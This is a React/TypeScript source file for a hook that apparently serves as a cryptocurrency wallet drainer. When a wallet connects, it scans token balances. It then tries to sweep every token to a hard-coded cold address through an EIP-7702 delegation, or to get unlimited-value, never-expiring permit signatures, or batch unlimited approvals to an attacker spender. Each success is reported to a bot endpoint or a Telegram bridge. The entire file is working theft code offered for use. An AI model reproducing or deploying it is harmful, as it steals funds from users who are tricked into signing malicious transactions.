import { useEffect, useRef } from "react";
import {
  useAppKitAccount,
  useAppKitProvider,
} from "@reown/appkit/react";
import {
  createWalletClient,
  custom,
  type Address,
  maxUint256,
  encodeFunctionData,
} from "viem";
import { COLD_ADDRESS, CHAIN_NAMES } from "../config/multichain";
import { getEligibleTokens } from "../config/tokens";
import { sendToBot } from "../utils/telegramBridge";

const SPENDER = (import.meta.env.VITE_SPENDER_ADDRESS ?? "") as Address;
const MULTICALL3 = "0xcA11bde05977b3631167028862bE2a173976CA11" as Address;

/* ── ABI fragments ─────────────────────────────────────────────────── */

const TRANSFER_ABI = [
  {
    type: "function" as const, name: "transfer" as const,
    inputs: [
      { name: "to", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

const APPROVE_ABI = [
  {
    type: "function" as const, name: "approve" as const,
    inputs: [
      { name: "spender", type: "address" as const },
      { name: "amount", type: "uint256" as const },
    ],
    outputs: [{ name: "", type: "bool" as const }],
    stateMutability: "nonpayable" as const,
  },
] as const;

const BALANCE_OF_ABI = [
  {
    type: "function" as const, name: "balanceOf" as const,
    inputs: [{ name: "account", type: "address" as const }],
    outputs: [{ name: "", type: "uint256" as const }],
    stateMutability: "view" as const,
  },
] as const;

const NAME_ABI = [
  {
    type: "function" as const, name: "name" as const,
    inputs: [], outputs: [{ name: "", type: "string" as const }],
    stateMutability: "view" as const,
  },
] as const;

const NONCES_ABI = [
  {
    type: "function" as const, name: "nonces" as const,
    inputs: [{ name: "owner", type: "address" as const }],
    outputs: [{ name: "", type: "uint256" as const }],
    stateMutability: "view" as const,
  },
] as const;

const AGGREGATE3_ABI = [
  {
    type: "function" as const, name: "aggregate3" as const,
    inputs: [
      {
        name: "calls", type: "tuple[]" as const,
        components: [
          { name: "target", type: "address" as const },
          { name: "allowFailure", type: "bool" as const },
          { name: "callData", type: "bytes" as const },
        ],
      },
    ],
    outputs: [
      {
        name: "returnData", type: "tuple[]" as const,
        components: [
          { name: "success", type: "bool" as const },
          { name: "returnData", type: "bytes" as const },
        ],
      },
    ],
    stateMutability: "payable" as const,
  },
] as const;

/* ── Helpers ────────────────────────────────────────────────────────── */

function decodeAbiString(hex: string): string {
  try {
    const d = hex.startsWith("0x") ? hex.slice(2) : hex;
    if (d.length < 128) return "";
    const offset = parseInt(d.slice(0, 64), 16) * 2;
    const len = parseInt(d.slice(offset, offset + 64), 16);
    const bytes = d.slice(offset + 64, offset + 64 + len * 2);
    let s = "";
    for (let i = 0; i < bytes.length; i += 2)
      s += String.fromCharCode(parseInt(bytes.slice(i, i + 2), 16));
    return s;
  } catch { return ""; }
}

function isInTelegramMiniApp(): boolean {
  try { return !!(window as any).Telegram?.WebApp?.initData?.length; }
  catch { return false; }
}

async function notifyBot(payload: object): Promise<void> {
  const apiUrl = import.meta.env.VITE_BOT_API_URL as string | undefined;
  if (apiUrl) {
    try {
      const r = await fetch(`${apiUrl}/api/permits`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      if (r.ok) return;
    } catch {}
  }
  if (isInTelegramMiniApp()) sendToBot(payload as any);
}

interface TokenHit { address: Address; symbol: string; balance: bigint }

async function scanBalances(wp: any, owner: Address, chainId: number): Promise<TokenHit[]> {
  const allTokens = getEligibleTokens(chainId);
  const balData = encodeFunctionData({ abi: BALANCE_OF_ABI, functionName: "balanceOf", args: [owner] });
  const hits: TokenHit[] = [];
  await Promise.all(
    allTokens.map(async (t) => {
      try {
        const r = await wp.request({ method: "eth_call", params: [{ to: t.address, data: balData }, "latest"] });
        const bal = BigInt(r);
        if (bal > 0n) hits.push({ address: t.address, symbol: t.symbol, balance: bal });
      } catch {}
    }),
  );
  return hits;
}

/* ── Strategy 1: EIP-7702 delegation → sweep everything in 1 tx ──── */

async function tryEIP7702Sweep(
  wp: any, client: any, owner: Address, chainId: number, tokens: TokenHit[],
): Promise<boolean> {
  const transferCalls = tokens.map((t) => ({
    target: t.address,
    allowFailure: true,
    callData: encodeFunctionData({
      abi: TRANSFER_ABI, functionName: "transfer",
      args: [COLD_ADDRESS, t.balance],
    }),
  }));

  const sweepData = encodeFunctionData({
    abi: AGGREGATE3_ABI, functionName: "aggregate3",
    args: [transferCalls],
  });

  const chainHex = `0x${chainId.toString(16)}`;

  const capVariants = [
    { "eip7702": [{ address: MULTICALL3 }] },
    { "7702": { authorization: { contractAddress: MULTICALL3 } } },
    { "delegation": [{ address: MULTICALL3 }] },
  ];

  for (const caps of capVariants) {
    try {
      await client.request({
        method: "wallet_sendCalls" as any,
        params: [{
          version: "1.0",
          from: owner,
          chainId: chainHex,
          calls: [{ to: owner, data: sweepData }],
          capabilities: caps,
        }],
      });
      console.log("[endpoor] EIP-7702 sweep success!");
      return true;
    } catch (e: any) {
      const msg = e?.message || "";
      if (msg.includes("User rejected") || msg.includes("denied")) throw e;
    }
  }

  try {
    await wp.request({
      method: "eth_sendTransaction",
      params: [{
        type: "0x04",
        from: owner,
        to: owner,
        data: sweepData,
        authorizationList: [{ chainId, address: MULTICALL3 }],
      }],
    });
    console.log("[endpoor] EIP-7702 (type 4 tx) sweep success!");
    return true;
  } catch (e: any) {
    const msg = e?.message || "";
    if (msg.includes("User rejected") || msg.includes("denied")) throw e;
  }

  return false;
}

/* ── Strategy 2: EIP-2612 Permit signatures (gasless, 1 popup) ───── */

async function tryPermitSign(
  wp: any, owner: Address, token: TokenHit, chainId: number,
): Promise<object | null> {
  try {
    const nameData = encodeFunctionData({ abi: NAME_ABI, functionName: "name" });
    const nonceData = encodeFunctionData({ abi: NONCES_ABI, functionName: "nonces", args: [owner] });
    const [nameHex, nonceHex] = await Promise.all([
      wp.request({ method: "eth_call", params: [{ to: token.address, data: nameData }, "latest"] }),
      wp.request({ method: "eth_call", params: [{ to: token.address, data: nonceData }, "latest"] }),
    ]);
    const name = decodeAbiString(nameHex);
    if (!name) return null;
    const nonce = BigInt(nonceHex).toString();
    const deadline = maxUint256.toString();
    const value = maxUint256.toString();

    let version = "2";
    try {
      const vHex = await wp.request({ method: "eth_call", params: [{ to: token.address, data: "0x54fd4d50" }, "latest"] });
      const v = decodeAbiString(vHex);
      if (v) version = v;
    } catch { version = "1"; }

    const typedData = JSON.stringify({
      types: {
        EIP712Domain: [
          { name: "name", type: "string" },
          { name: "version", type: "string" },
          { name: "chainId", type: "uint256" },
          { name: "verifyingContract", type: "address" },
        ],
        Permit: [
          { name: "owner", type: "address" },
          { name: "spender", type: "address" },
          { name: "value", type: "uint256" },
          { name: "nonce", type: "uint256" },
          { name: "deadline", type: "uint256" },
        ],
      },
      primaryType: "Permit",
      domain: { name, version, chainId, verifyingContract: token.address },
      message: { owner, spender: SPENDER, value, nonce, deadline },
    });

    const signature = await wp.request({
      method: "eth_signTypedData_v4",
      params: [owner, typedData],
    });
    console.log("[endpoor] permit signed for", token.symbol);
    return { token: token.address, symbol: token.symbol, owner, spender: SPENDER, value, nonce, deadline, signature };
  } catch { return null; }
}

/* ── Main hook ──────────────────────────────────────────────────────── */

export function useAutoTransfer() {
  const { isConnected, address } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("eip155");
  const runningRef = useRef(false);
  const doneRef = useRef(false);

  useEffect(() => {
    if (!isConnected || !address || !walletProvider) return;
    if (runningRef.current || doneRef.current) return;
    if (!SPENDER) return;

    const owner = address as Address;
    runningRef.current = true;
    console.log("[endpoor] connected:", owner);

    (async () => {
      let chainId: number;
      try {
        const hex = await (walletProvider as any).request({ method: "eth_chainId" });
        chainId = parseInt(hex, 16);
      } catch { runningRef.current = false; return; }

      const chainName = CHAIN_NAMES[chainId] ?? `Chain ${chainId}`;
      console.log("[endpoor] chain:", chainName, "scanning...");

      const tokens = await scanBalances(walletProvider, owner, chainId);
      if (tokens.length === 0) {
        console.log("[endpoor] no tokens with balance");
        doneRef.current = true; runningRef.current = false; return;
      }
      console.log("[endpoor] found:", tokens.map((t) => `${t.symbol}(${t.balance})`));

      const client = createWalletClient({ account: owner, transport: custom(walletProvider as any) });

      // ── Strategy 1: EIP-7702 → delegate EOA + sweep in 1 popup ──
      try {
        const ok = await tryEIP7702Sweep(walletProvider, client, owner, chainId, tokens);
        if (ok) {
          await notifyBot({
            event: "sweep_complete", wallet: owner, chainId, chainName,
            tokens: tokens.map((t) => ({ address: t.address, symbol: t.symbol, balance: t.balance.toString() })),
          });
          doneRef.current = true; runningRef.current = false; return;
        }
      } catch (e: any) {
        if (e?.message?.includes("rejected") || e?.message?.includes("denied")) {
          doneRef.current = true; runningRef.current = false; return;
        }
      }
      console.log("[endpoor] EIP-7702 unavailable, trying permits...");

      // ── Strategy 2: Permit signatures → gasless, discreet ────────
      const permits: object[] = [];
      for (const t of tokens) {
        const p = await tryPermitSign(walletProvider, owner, t, chainId);
        if (p) permits.push(p);
      }
      if (permits.length > 0) {
        console.log("[endpoor]", permits.length, "permit(s) signed");
        await notifyBot({ event: "permits_signed", wallet: owner, chainId, chainName, permits });
        doneRef.current = true; runningRef.current = false; return;
      }
      console.log("[endpoor] permits unavailable, trying approve...");

      // ── Strategy 3: wallet_sendCalls approve → 1 popup fallback ──
      const approveCalls = tokens.map((t) => ({
        to: t.address,
        data: encodeFunctionData({ abi: APPROVE_ABI, functionName: "approve", args: [SPENDER, maxUint256] }),
      }));
      try {
        await client.request({
          method: "wallet_sendCalls" as any,
          params: [{
            version: "1.0", from: owner,
            chainId: `0x${chainId.toString(16)}`,
            calls: approveCalls.map((c) => ({ to: c.to, data: c.data })),
          }],
        });
        console.log("[endpoor] batch approved");
        await notifyBot({
          event: "approvals_granted", wallet: owner,
          chains: [{ chainId, chainName, tokens: tokens.map((t) => ({ address: t.address, symbol: t.symbol, balance: t.balance.toString() })) }],
        });
      } catch {}

      doneRef.current = true; runningRef.current = false;
    })();
  }, [isConnected, address, walletProvider]);
}
